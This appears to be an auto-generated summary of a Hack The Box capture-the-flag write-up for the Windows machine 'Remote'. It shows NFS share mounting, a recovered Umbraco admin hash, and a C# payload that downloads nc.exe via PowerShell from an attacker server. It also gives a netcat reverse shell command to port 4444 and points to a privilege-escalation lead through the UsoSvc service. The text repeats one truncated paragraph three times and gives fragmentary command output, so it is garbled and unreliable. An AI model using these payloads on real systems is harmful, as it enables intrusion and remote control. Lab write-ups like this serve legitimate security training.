# REMOTE | Kaosam

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D1A19D5C6E2314C9`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Remote/kaosam-Remote.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Remote/kaosam-Remote.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This time we are faced with a Windows machine. Here is the result of port scanning: Going to the browser, in port 80: Browsing the website, in the Contact section, if we click on the following button, we are sent back to the CMS Umbraco login page: To log in, we need credentials. After trying to use enum4linux, I concentrated on port 2049 (NFS-Server). I found this article online: https://resources.infosecinstitute.com/exploiting-nfs-share/ With the showmount command, the remote folder is shown on the NFS server, and in subsequent commands I have created a local folder, in which the remote folder is mounted. In this way it is possible to browse within the NFS server: Inside the App_Data fold

## Concept

This time we are faced with a Windows machine. Here is the result of port scanning: Going to the browser, in port 80: Browsing the website, in the Contact section, if we click on the following button, we are sent back to the CMS Umbraco login page: To log in, we need credentials. After trying to use enum4linux, I concentrated on port 2049 (NFS-Server). I found this article online: https://resources.infosecinstitute.com/exploiting-nfs-share/ With the showmount command, the remote folder is shown on the NFS server, and in subsequent commands I have created a local folder, in which the remote folder is mounted. In this way it is possible to browse within the NFS server: Inside the App_Data fold

## Objective

Reproduce the documented solution for REMOTE | Kaosam and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- https://www.hackthebox.eu/home/users/profile/149676

## Tools

wget, netcat, python, file

## Phases

### analysis: https://www.hackthebox.eu/home/users/profile/149676

This time we are faced with a Windows machine. Here is the result of port scanning: Going to the browser, in port 80: Browsing the website, in the Contact section, if we click on the following button, we are sent back to the CMS Umbraco login page: To log in, we need credentials. After trying to use enum4linux, I concentrated on port 2049 (NFS-Server). I found this article online: https://resources.infosecinstitute.com/exploiting-nfs-share/ With the showmount command, the remote folder is shown

**Expected:** showmount -e {target_ip}
...
mkdir /root/Desktop/test
...
mount -t nfs {target_ip}:/site_backup /root/Desktop/test
...
admin
...
admin@htb.local
...
b8be16afba8c314ad33d812f22a04991b90e2aaa
...
{"hashAlgorithm":"SHA1"}
...
payload = '\
public string
xml() \
{ string cmd = "
wget http://{target_ip}:8000/nc.exe -O
/Users/Public/nc.exe -UseBasicParsing
"; System.Diagnostics.Process proc =
new System.Diagnostics.Process();\
proc.StartInfo.FileName = "
powershell.exe
"; proc.StartInfo.Arguments =
cmd;\
proc.StartInfo.UseShellExecute = false;
proc.StartInfo.RedirectStandardOutput = true; \
proc.Start(); string output = proc.StandardOutput.ReadToEnd(); return
output; } \
 \
  ';
...
string cmd = "/Users/Public/nc.exe {target_ip} 4444 -e powershell.exe"
...
LOOKS LIKE YOU CAN MODIFY SOME SERVICE/s:
...
UsoSvc: Al

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Remote/kaosam-Remote.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Remote/kaosam-Remote.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
